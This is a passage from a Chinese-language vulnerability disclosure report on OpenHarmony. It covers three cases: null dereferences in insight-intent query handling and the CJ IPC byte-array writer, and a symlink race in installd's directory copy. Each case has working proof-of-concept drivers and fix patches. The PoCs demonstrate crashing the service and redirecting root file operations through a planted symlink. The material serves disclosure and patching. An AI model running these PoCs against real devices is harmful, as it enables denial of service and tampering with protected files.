     if (!cvtFunc(srcDataInfo.buffer, rgbDataInfo, destInfo, srcDataInfo.colorSpace)) {

```

---

## insight_intent_query_type_null_deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime |
| 源码文件 | foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/insight_intent_execute_manager.cpp:1601-1635（CheckAndUpdateQueryEntityParam：权限检查后无 queryType 白名单） |
| 关键行号 | [1601, 1687] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/insight_intent_execute_manager.cpp:1601-1635（CheckAndUpdateQueryEntityParam：权限检查后无 queryType 白名单）` 关键行号 [1601, 1687]，摘自案例目录 `source_snippet.txt`）：

```c
        } else {
            TAG_LOGD(AAFwkTag::INTENT,
                "ExecuteIntentDone already handled, skip error notify, intentId: %{public}" PRIu64, intentId);
        }
        if (record->callerToken != nullptr && record->deathRecipient != nullptr) {
            record->callerToken->RemoveDeathRecipient(record->deathRecipient);
        }
        records_.erase(intentId);
    }
    TAG_LOGD(AAFwkTag::INTENT, "removed %{public}zu records, remaining: %{public}zu",
        toRemove.size(), records_.size());
}

int32_t InsightIntentExecuteManager::CheckAndUpdateQueryEntityParam(uint64_t key,
    const sptr<IRemoteObject> &callerToken, std::shared_ptr<AppExecFwk::InsightIntentQueryParam> &param,
    const std::string &callerBundleName)
{
    TAG_LOGD(AAFwkTag::INTENT, "called");
    int32_t result = CheckCallerPermission();
    if (result != ERR_OK) {
        return result;
    }

    if (callerToken == nullptr || param == nullptr) {
        TAG_LOGE(AAFwkTag::INTENT, "null callerToken or param");
        return ERR_INVALID_VALUE;
    }

    const std::string &queryType = param->queryEntityParam_.queryType_;
    if (queryType.compare("all") != 0 && queryType.compare("byProperty") != 0) {
        TAG_LOGE(AAFwkTag::INTENT, "invalid queryType: %{public}s", queryType.c_str());
        return ERR_INVALID_VALUE;
    }

    if (param->userId_ == DEFAULT_INVAL_VALUE) {
        param->userId_ = IPCSkeleton::GetCallingUid() / AppExecFwk::Constants::BASE_USER_RANGE;
    }

    uint64_t intentId = 0;
    ExecuteParam execParam;
    execParam.callerBundleName = callerBundleName;
    InsightIntentExecuteRecordParam addParam;
    addParam.key = key;
    addParam.callerToken = callerToken;
    addParam.bundleName = param->bundleName_;
    addParam.execParam = execParam;
    result = AddRecord(addParam, intentId);
    if (result != ERR_OK) {
        TAG_LOGE(AAFwkTag::INTENT, "add record failed, result:%{public}d", result);
        return result;
    }
    param->intentId_ = intentId;
    return ERR_OK;
}

std::shared_ptr<AbilityRuntime::InsightIntentEntityInfo> InsightIntentExecuteManager::CheckEntityQueryable(
    const ExtractInsightIntentInfo& intentInfo, const std::string& className,
    const AppExecFwk::InsightIntentQueryEntityParam& queryEntityParam)
{
    TAG_LOGD(AAFwkTag::INTENT, "called");
    if (className.empty()) {
        TAG_LOGW(AAFwkTag::INTENT, "className is empty");
        return nullptr;
    }

    if (queryEntityParam.queryType_.compare("byProperty") == 0 && queryEntityParam.parameters_ == nullptr) {
        TAG_LOGW(AAFwkTag::INTENT, "parameters is nullptr");
        return nullptr;
    }

    if (intentInfo.entities.size() <= 0) {
        return nullptr;
    }

    for (size_t i = 0; i < intentInfo.entities.size(); i++) {
        const auto& entity = intentInfo.entities[i];
        TAG_LOGD(AAFwkTag::INTENT, "queryClassName:%{public}s, entityid:%{public}s, className:%{public}s,"
            "parentClassName:%{public}s, isQueryable:%{public}d, supportedProperty count:%{public}zu",
            className.c_str(), entity.entityId.c_str(), entity.className.c_str(), entity.parentClassName.c_str(),
            entity.isQueryable(), entity.supportedQueryProperties.size());

        if (!entity.isQueryable() || entity.className.compare(className) != 0) {
            continue;
        }

        if (queryEntityParam.queryType_.compare("all") == 0) {
            return std::make_shared<AbilityRuntime::InsightIntentEntityInfo>(entity);
        }

        bool found = true;
        auto queryKeys = queryEntityParam.parameters_->KeySet();
        for (const std::string& key : queryKeys) {
            TAG_LOGD(AAFwkTag::INTENT, "start check query key %{public}s", key.c_str());
            auto it = std::find(entity.supportedQueryProperties.begin(), entity.supportedQueryProperties.end(), key);
            if (it == entity.supportedQueryProperties.end()) {
                TAG_LOGW(AAFwkTag::INTENT, "query key %{public}s not found 
```

### 2. 漏洞详细描述

CheckAndUpdateQueryEntityParam（L1601-1635）在 CheckCallerPermission 与判空后，不校验 queryEntityParam_.queryType_，直接 AddRecord 返回。随后 QueryEntityInfo 调 GenerateQueryEntityWant（L1704），L1718 调 CheckEntityQueryable（L1637-1687）。该函数只在 L1647 处理 "byProperty" 且 parameters_==nullptr 的空指针保护，在 L1667 对 "all" 直接返回实体；其余任意 queryType 会落到 L1672 `auto queryKeys = queryEntityParam.parameters_->KeySet();`。当调用方把 queryType_ 设为非 "all"/"byProperty"（如 "invalid"）、parameters_ 保持 nullptr，且 className 匹配到 intentInfo.entities 里一个 isQueryable() 为真的实体（entity.parentClassName == "insightIntent.AppIntentEntity"）时，parameters_ 空指针解引用 → Focus/AMS 进程崩溃。修复：上游 7cdf147c 在 CheckAndUpdateQueryEntityParam 增加 queryType 白名单（all/byProperty）并拒绝其它值。

**触发条件**：调用方通过 CheckCallerPermission（shell，或 isSystemAppCall 且（callerBundleName==targetBundleName 或具有 EXECUTE_INSIGHT_INTENT 权限））；QueryEntityInfo 入参 queryEntityParam_.queryType_ = 任意非 "all"/"byProperty" 字符串（如 "invalid"），parameters_ = nullptr；bundleName/moduleName/intentName/className 指向已安装且含 queryable 实体（parentClassName="insightIntent.AppIntentEntity"）的 insight intent。

**影响路径**：AMS IPC QueryEntityInfo（ability_manager_stub.cpp:4748-4767 → ability_manager_service.cpp:16728 QueryEntityInfo → L16755 CheckAndUpdateQueryEntityParam → L16763 GenerateQueryEntityWant → L1718 CheckEntityQueryable）

### 3. PoC 源代码

```c
/* Reproduction driver for insight-intent query-entity null-pointer deref (CWE-476).
 *
 * Case: insight_intent_query_type_null_deref
 * Defect: foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/
 *   insight_intent_execute_manager.cpp (本地 2026-12-10 01:22 快照，修复前)
 *   L1601 CheckAndUpdateQueryEntityParam: permission + null check, no queryType validation.
 *   L1637 CheckEntityQueryable:
 *     L1647  if (queryType == "byProperty" && parameters_ == nullptr) return nullptr;
 *     L1667  if (queryType == "all") return entity;
 *     L1672  auto queryKeys = queryEntityParam.parameters_->KeySet();  // any other type
 *   A non-JS direct IPC caller sends queryType="invalid", parameters_=nullptr;
 *   className matches a queryable entity (parentClassName=="insightIntent.AppIntentEntity")
 *   -> nullptr dereference crashes AMS.
 *
 * Upstream fix 7cdf147c (2026-12-13): whitelist {"all","byProperty"} in
 * CheckAndUpdateQueryEntityParam (present in gitcode master 9e413b4d, absent in v7.0).
 *
 * Build: bash tools/harness/repro/query_entity_type/build.sh [control]
 */
#include "shim.h"

#include <cstdio>
#include <cstring>

namespace OHOS {
namespace AAFwk {
#include "extracted.inc"
}  // namespace AAFwk
}  // namespace OHOS

using namespace OHOS::AAFwk;

static OHOS::AbilityRuntime::InsightIntentEntityInfo makeEntity()
{
    OHOS::AbilityRuntime::InsightIntentEntityInfo e;
    e.entityId = "entity1";
    e.className = "com.example.TestEntity";
    e.parentClassName = "insightIntent.AppIntentEntity";  // isQueryable() == true
    e.supportedQueryProperties = {"propA", "propB"};
    return e;
}

static int run_case(bool control)
{
    ExtractInsightIntentInfo intentInfo;
    intentInfo.entities.push_back(makeEntity());

    OHOS::AppExecFwk::InsightIntentQueryEntityParam param;
    if (control) {
        param.queryType_ = "all";
        param.parameters_ = nullptr;
    } else {
        param.queryType_ = "invalid";  /* non-JS direct IPC caller supplies an unknown type */
        param.parameters_ = nullptr;
    }

    fprintf(stderr, "[run] %s queryType=%s parameters_=%p className=%s\n",
        control ? "control" : "trigger", param.queryType_.c_str(),
        static_cast<void *>(param.parameters_.get()), "com.example.TestEntity");
    fflush(stderr);

    InsightIntentExecuteManager mgr;
    auto ret = mgr.CheckEntityQueryable(intentInfo, "com.example.TestEntity", param);
    fprintf(stderr, "[run] CheckEntityQueryable returned %s\n", ret ? "entity" : "nullptr");
    return 0;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}

```

**PoC 使用方法**：
['bash tools/harness/repro/query_entity_type/build.sh          # trigger -> ASan SEGV READ at 0x10, exit 1', 'bash tools/harness/repro/query_entity_type/build.sh control  # returns entity, exit 0']

### 4. 影响分析

**影响的代码模块**：foundation/ability/ability_runtime

**影响的功能模块**：foundation/ability/ability_runtime · services/abilitymgr/src/insight_intent

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 1 = 符号探测 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 CheckAndUpdateQueryEntityParam 校验 queryEntityParam_ 的 queryType_ 仅允许 "all"/"byProperty"，否则返回 ERR_INVALID_VALUE（与上游 7cdf147c 一致）；同时在 CheckEntityQueryable 中为所有非 "all" 分支统一判 parameters_ 非空（防御纵深）。见 cases/insight_intent_query_type_null_deref/patch.diff（镜像 patches/insight_intent_query_type_null_deref.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/insight_intent_execute_manager.cpp
+++ b/foundation/ability/ability_runtime/services/abilitymgr/src/insight_intent/insight_intent_execute_manager.cpp
@@ -1613,6 +1613,12 @@
         return ERR_INVALID_VALUE;
     }
 
+    const std::string &queryType = param->queryEntityParam_.queryType_;
+    if (queryType.compare("all") != 0 && queryType.compare("byProperty") != 0) {
+        TAG_LOGE(AAFwkTag::INTENT, "invalid queryType: %{public}s", queryType.c_str());
+        return ERR_INVALID_VALUE;
+    }
+
     if (param->userId_ == DEFAULT_INVAL_VALUE) {
         param->userId_ = IPCSkeleton::GetCallingUid() / AppExecFwk::Constants::BASE_USER_RANGE;
     }

```

---

## installd_copydir_dest_symlink

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | services/bundlemgr/src/installd/installd_operator.cpp:4407-4495 |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-59, CWE-367 |

> 源码片段（`services/bundlemgr/src/installd/installd_operator.cpp:4407-4495` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
    if (!IsValidPathByBundleDirScene(BundleDirScene::EXTRACT_HNP_FILES, targetPath)) {
        LOG_E(BMS_TAG_INSTALLD, "BuildHnpTargetPath invalid targetPath");
        return false;
    }
    return true;
}

bool InstalldOperator::CopyDir(const std::string &sourceDir, const std::string &destinationDir)
{
    LOG_D(BMS_TAG_INSTALLD, "sourceDir is %{public}s, destinationDir is %{public}s",
        sourceDir.c_str(), destinationDir.c_str());
    if (sourceDir.empty() || destinationDir.empty()) {
        LOG_E(BMS_TAG_INSTALLD, "Copy dir failed due to sourceDir or destinationDir is empty");
        return false;
    }

    std::string realPath = "";
    if (!PathToRealPath(sourceDir, realPath)) {
        LOG_E(BMS_TAG_INSTALLD, "sourceDir(%{public}s) is not real path", sourceDir.c_str());
        return false;
    }

    if (!OHOS::ForceCreateDirectory(destinationDir)) {
        LOG_E(BMS_TAG_INSTALLD, "Failed to create destination directory");
        return false;
    }

    DIR* directory = opendir(realPath.c_str());
    if (directory == nullptr) {
        LOG_E(BMS_TAG_INSTALLD, "open dir(%{public}s) fail, errno:%{public}d", realPath.c_str(), errno);
        return false;
    }

    struct dirent *ptr = nullptr;
    while ((ptr = readdir(directory)) != nullptr) {
        std::string currentName(ptr->d_name);
        if (currentName.compare(".") == 0 || currentName.compare("..") == 0) {
            continue;
        }

        std::string curPath = sourceDir + ServiceConstants::PATH_SEPARATOR + currentName;
        std::string destPath = destinationDir + ServiceConstants::PATH_SEPARATOR + currentName;
        if (ptr->d_type == DT_DIR) {
            if (!CopyDir(curPath, destPath)) {
                LOG_E(BMS_TAG_INSTALLD, "Create directory(%{public}s) fail", curPath.c_str());
            }
            continue;
        }
        struct stat fileStat;
        if (stat(curPath.c_str(), &fileStat) != 0) {
            LOG_E(BMS_TAG_INSTALLD, "Failed to get file info: %s", curPath.c_str());
            continue;
        }
        if (CopyFile(curPath, destPath)) {
            ChangeFileAttr(destPath, fileStat.st_uid, fileStat.st_gid);
            if (chmod(destPath.c_str(), fileStat.st_mode) != 0) {
                LOG_E(BMS_TAG_INSTALLD, "chmod file(%{public}s) fail", destPath.c_str());
            }
        } else {
            LOG_E(BMS_TAG_INSTALLD, "Copy file(%{public}s) to (%{public}s) fail", curPath.c_str(), destPath.c_str());
        }
    }
    closedir(directory);
    return true;
}

ErrCode InstalldOperator::DeleteCertAndRemoveKey(const std::string &path)
{
    if (path.empty() || path.size() > Constants::BMS_MAX_PATH_LENGTH) {
        LOG_E(BMS_TAG_INSTALLD, "path is empty or size is too large");
        return ERR_APPEXECFWK_INSTALLD_PARAM_ERROR;
    }
    std::vector<unsigned char> certData;
    if (!ReadCert(path, certData)) {
        LOG_E(BMS_TAG_INSTALLD, "read cert failed");
        return ERR_APPEXECFWK_ENTERPRISE_CERT_READ_CERT_FAILED;
    }
    std::string tempPath = path + ServiceConstants::DELETE_CERT_PREFIX;
    if (!RenameFile(path, tempPath)) {
        LOG_E(BMS_TAG_INSTALLD, "rename to tempPath failed, errno: %{public}d", errno);
        return ERR_APPEXECFWK_ENTERPRISE_CERT_RENAME_CERT_FAILED;
    }
#if defined(CODE_SIGNATURE_ENABLE)
    Security::CodeSign::ByteBuffer byteBuffer;
    byteBuffer.CopyFrom(reinterpret_cast<const uint8_t *>(certData.data()), static_cast<int32_t>(certData.size()));
    ErrCode ret = Security::CodeSign::CodeSignUtils::RemoveKeyForEnterpriseResign(byteBuffer);

```

### 2. 漏洞详细描述

installd 中多处「先按路径检查、再按路径操作」的形态：access()/stat() 确认目标存在或读取其 mode/uid 之后，再用 chmod()/chown() 对同一路径操作。这两类系统调用都跟随符号链接，检查与使用之间存在窗口，且目标路径可能位于应用可写的目录中。CopyDir 的对比最能说明问题：同一循环里链接分支用 fchownat(AT_SYMLINK_NOFOLLOW)、源侧有 PathToRealPath 归一化，唯独普通文件的目的侧三处全是裸路径。同文件另有 O_NOFOLLOW（L4244、L7554）与 lsetfilecon（不跟随）的先例，说明防护手段现成，属遗漏而非不知情。

**触发条件**：在目的目录中预先放置一个符号链接（指向目标文件），随后触发 CopyDir 拷贝同名普通文件：ofstream 截断目标文件，chown 把目标属主改为传入的 uid/gid，chmod 改其权限。三步均以 installd 的 root 身份执行。

**影响路径**：应用安装/更新时由 installd（root）执行目录拷贝 InstalldOperator::CopyDir（installd_operator.cpp:4167）：若目的目录位于应用可写路径，应用可预置指向目标文件的符号链接；CopyDir 普通文件分支在 CopyFile 后调用 ChangeFileAttr/chmod(destPath) 跟随符号链接，以 root 权限修改目标文件属主/权限（同函数链接分支已用 fchownat NOFOLLOW，普通文件分支缺少同等加固）。

### 3. PoC 源代码

```c
/* Primitive demonstration for installd_copydir_dest_symlink (CWE-59).
 *
 * This is NOT a driver against installd — that daemon runs as root and is driven
 * over IPC, which cannot be reproduced in an isolated harness. What this program
 * demonstrates is the primitive the case rests on: the exact three operations
 * CopyDir performs on its destination path all follow a pre-existing symlink.
 *
 *   CopyFile        -> std::ofstream out(destinationFile)   (truncates, follows)
 *   ChangeFileAttr  -> chown(filePath, uid, gid)            (follows)
 *   CopyDir         -> chmod(destPath, mode)                (follows)
 *
 * Here the same three system calls are applied to a symlink planted at the
 * destination and you can watch the *target* file change.
 *
 * Build: cc -O1 -o poc_symlink poc.c
 * Run:   ./poc_symlink        (in a scratch directory)
 *
 * Expected: the target file loses its content, and its mode changes. That is
 * what installd would do to the symlink target as root.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static void show(const char *label, const char *path)
{
    struct stat st;
    char buf[64] = {0};
    int fd = open(path, O_RDONLY);
    ssize_t n = (fd >= 0) ? read(fd, buf, sizeof(buf) - 1) : -1;
    if (fd >= 0) {
        close(fd);
    }
    if (stat(path, &st) != 0) {
        printf("%-22s stat failed: %s\n", label, strerror(errno));
        return;
    }
    printf("%-22s mode=%04o size=%lld content=\"%.*s\"\n", label,
           (unsigned)(st.st_mode & 07777), (long long)st.st_size,
           n > 0 ? (int)n : 0, buf);
}

int main(void)
{
    const char *dir = "./wt_symlink_demo";        /* 应用可写的目的目录 */
    char target[256], link[256], src[256];
    /* 受保护文件在目录之外；用绝对路径，避免相对链接按链接所在目录解析 */
    {
        char cwd[200];
        if (getcwd(cwd, sizeof(cwd)) == NULL) { perror("getcwd"); return 1; }
        snprintf(target, sizeof(target), "%s/wt_symlink_target.conf", cwd);
    }
    snprintf(link, sizeof(link), "%s/payload.txt", dir);
    snprintf(src, sizeof(src), "%s/payload.src", dir);

    if (mkdir(dir, 0755) != 0 && errno != EEXIST) {
        perror("mkdir");
        return 1;
    }
    /* 目标文件：模拟受保护的文件 */
    int fd = open(target, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { perror("open target"); return 1; }
    write(fd, "PROTECTED-CONTENT", 17);
    close(fd);

    /* 攻击者预置的符号链接，指向目标 */
    unlink(link);
    if (symlink(target, link) != 0) { perror("symlink"); return 1; }

    /* 待拷贝的源文件 */
    fd = open(src, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { perror("open src"); return 1; }
    write(fd, "X", 1);
    close(fd);

    printf("--- 前置状态 ---\n");
    show("target", target);
    show("dest(symlink)", link);

    /* ① CopyFile：ofstream 语义 = O_WRONLY|O_CREAT|O_TRUNC，跟随链接 */
    int out = open(link, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (out >= 0) {
        write(out, "X", 1);
        close(out);
    }

    /* ② ChangeFileAttr：chown 按路径，跟随链接。非 root 下 chown 到自身是允许的 */
    (void)chown(link, getuid(), getgid());

    /* ③ chmod 按路径，跟随链接 */
    (void)chmod(link, 0666);

    printf("--- 三步之后 ---\n");
    show("target", target);
    show("dest(symlink)", link);

    printf("\n如果 target 的内容被截断、mode 变成 0666，说明三步全部作用在链接目标上——\n"
           "installd 以 root 执行同样序列时，改动的是任意指定的文件。\n");
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：foundation/bundlemanager/bundle_framework

**影响的功能模块**：foundation/bundlemanager/bundle_framework · services/bundlemgr/src/installd

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 符号探测 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

目的侧统一改为不跟随符号链接：拷贝前用 O_NOFOLLOW 打开目的文件（已有 L4244、L7554 的先例可参照），随后对已打开的 fd 调用 fchown/fchmod；或拷贝前用 fstatat(AT_SYMLINK_NOFOLLOW) 拒绝目的路径上的链接。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（installd_copydir_dest_symlink）
# 口径：CopyFile 拷贝前用 lstat 拒绝符号链接目的路径（lstat 不跟随）。
#       等价修法：改用 open(..., O_NOFOLLOW) + fd 写出；或对已打开的 fd 做 fchown/fchmod。
# 基线：/d/oh_full 对应检出（见 case.json）
# 生成：2026-12-15，由原始源文件机械生成
--- a/foundation/bundlemanager/bundle_framework/services/bundlemgr/src/installd/installd_operator.cpp
+++ b/foundation/bundlemanager/bundle_framework/services/bundlemgr/src/installd/installd_operator.cpp
@@ -2506,6 +2506,13 @@
         LOG_E(BMS_TAG_INSTALLD, "Copy file failed due to sourceFile or destinationFile is empty");
         return false;
     }
+    // 目的侧不接受符号链接：目的目录位于应用可写区域，攻击者可预置链接指向任意文件，
+    // 后续的 ofstream/chown/chmod 都会跟随它作用到链接目标上（见 CopyDir L4488-4493）。
+    struct stat dstStat = {};
+    if (lstat(destinationFile.c_str(), &dstStat) == 0 && S_ISLNK(dstStat.st_mode)) {
+        LOG_E(BMS_TAG_INSTALLD, "destination file(%{private}s) is a symlink, refuse", destinationFile.c_str());
+        return false;
+    }
 
     std::ifstream in(sourceFile);
     if (!in.is_open()) {

```

---

## ipc-cj-array-null-validation

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/ipc/interfaces/innerkits/cj |
| 源码文件 | foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp:367-386（CJ_WriteByteArray：length>0 时未判 data 是否为空） |
| 关键行号 | [367, 386] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp:367-386（CJ_WriteByteArray：length>0 时未判 data 是否为空）` 关键行号 [367, 386]，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
}

int32_t MessageSequenceImpl::CJ_WriteByteArray(CJByteArray value)
{
    if (nativeParcel_ == nullptr) {
        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
    }
    if (CheckWriteCapacity(BYTE_SIZE_8 * (value.len + 1))) {
        size_t pos = nativeParcel_->GetWritePosition();
        nativeParcel_->WriteUint32(value.len);
        bool result = false;
        for (size_t i = 0; i < value.len; i++) {
            result = nativeParcel_->WriteInt8(value.data[i]);
            if (!result) {
                nativeParcel_->RewindWrite(pos);
                ZLOGE(LOG_LABEL, "write int8 failed");
                return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
            }
        }
        return 0;
    }
    return errorDesc::CHECK_PARAM_ERROR;
}

int32_t MessageSequenceImpl::CJ_WriteShortArray(CJShortArray value)
{

```

### 2. 漏洞详细描述

CJ_WriteByteArray iterates value.data for a positive len without checking data for null.

**触发条件**：通过 CJ FFI 导出入口 FfiOHOSIPCWriteByteArray 传入 data=NULL、len=1 的字节数组（ByteArray head 允许为空），CJ_WriteByteArray 循环对 data[i] 解引用；len=0 或有效 data 为对照不崩，len>0 且 data=NULL 在真库上 SIGSEGV。

**影响路径**：foundation/communication/ipc/interfaces/innerkits/cj/src/ipc_ffi.cpp:365-381

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ IPC exported ABI.
 * ABI source: IPC interfaces/innerkits/cj/include/ipc_utils_ffi.h and ipc_ffi.h
 * at edc6f3ab59a5b6fbbda92c427e1e4da6f6d64ae3 (same as ipc_normal_roundtrip.c).
 * Candidate under test: CJ_WriteByteArray iterates value.data for a positive
 * len without checking data for null (message_sequence_impl.cpp).
 * No target implementation is copied into this client.
 *
 * Case matrix (each prints start/done markers unbuffered so run.log pinpoints
 * the failing case even on a raw crash):
 *   0  data=NULL, len=0    control: loop body never runs, expect no crash
 *   1  data=NULL, len=1    the candidate: expected zero-page read per source
 *   2  data=NULL, len=64   variant with larger len
 *   3  data=valid, len=1   post-crash control (skipped only if earlier case died)
 * Either outcome of case 1/2 is a valid experiment result: a crash
 * (SIGSEGV, run exit 139) confirms the candidate at real-library level; a
 * returned error code (printed as write_error) disproves reachability of the
 * unguarded loop in this build. Do not interpret anything without the log.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

typedef struct { int8_t *data; uint32_t len; } CJByteArray;
_Static_assert(sizeof(void *) == 8, "x86_64 caller required");
_Static_assert(offsetof(CJByteArray, len) == 8 && sizeof(CJByteArray) == 16,
               "unexpected array ABI");

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }
    int64_t (*create)(void) = (int64_t (*)(void))dlsym(library, "FfiRpcMessageSequenceImplCreate");
    void (*write_array)(int64_t, CJByteArray, int32_t *) =
        (void (*)(int64_t, CJByteArray, int32_t *))dlsym(library, "FfiRpcMessageSequenceImplWriteByteArray");
    if (!create || !write_array) { fputs("missing IPC export\n", stderr); return 4; }

    int8_t valid = 7;
    const struct { int8_t *data; uint32_t len; const char *name; } cases[] = {
        { NULL, 0, "null_len0_control" },
        { NULL, 1, "null_len1_candidate" },
        { NULL, 64, "null_len64_variant" },
        { &valid, 1, "valid_len1_postcontrol" },
    };
    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start\n", k, cases[k].name);
        int64_t id = create();
        printf("case=%zu create_id=%lld\n", k, (long long)id);
        if (id <= 0) { printf("case=%zu create_failed\n", k); return 5; }
        int32_t error = -1;
        CJByteArray input = { cases[k].data, cases[k].len };
        printf("case=%zu calling write_array data=%p len=%u\n", k,
               (void *)input.data, input.len);
        write_array(id, input, &error);
        printf("case=%zu name=%s done write_error=%d\n", k, cases[k].name, error);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_ipc_ffi.z.so 隔离构建 x86_64（IPC HEAD edc6f3ab，CJ 绑定与原仓 diff -qr 一致）dlopen 驱动 ipc_null_bytearray.c：对照（data=NULL len=0）→ write_error=0 正常返回；候选（data=NULL len=1）→ 立即 SIGSEGV（run.exit=139）；两次 ASLR gdb 复现 rip 落库内 file_offset 0x218c4（2026-10-21 复算；早期隔离构建记录为 0x1ed9b）。记录 docs/analysis/IPC_KV_REAL_LIBRARY_VALIDATION_20260928.md（PR #65）。 补丁验证（2026-12-21）：在构建工作区临时应用 patch.diff 后重建 libcj_ipc_ffi.z.so，四组输入无崩溃（case1/2 返回 1900009），合法数组写入读回回归 PASS，导出符号 114 项一致，证据见 tools/harness/repro/ipc_cj/patch_verification/。

### 4. 影响分析

**影响的代码模块**：foundation/communication/ipc/interfaces/innerkits/cj

**影响的功能模块**：foundation/communication/ipc/interfaces/innerkits/cj · src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 edc6f3ab 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

建议 WriteByteArray 的 CJ FFI 入口对（数组指针, 长度）组合校验：length>0 时数组指针判空并返回参数校验错误码，与同文件其他 FFI 转换的既有检查口径对齐（真库级 SIGSEGV 证据：工单 OHSA26-092953990）。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（ipc_cj_array_null_validation）
# 口径：CJ_WriteByteArray 对（数组指针, 长度）组合校验：len>0 时 data 判空，返回既有参数校验错误码。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
+++ b/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
@@ -369,6 +369,10 @@
     if (nativeParcel_ == nullptr) {
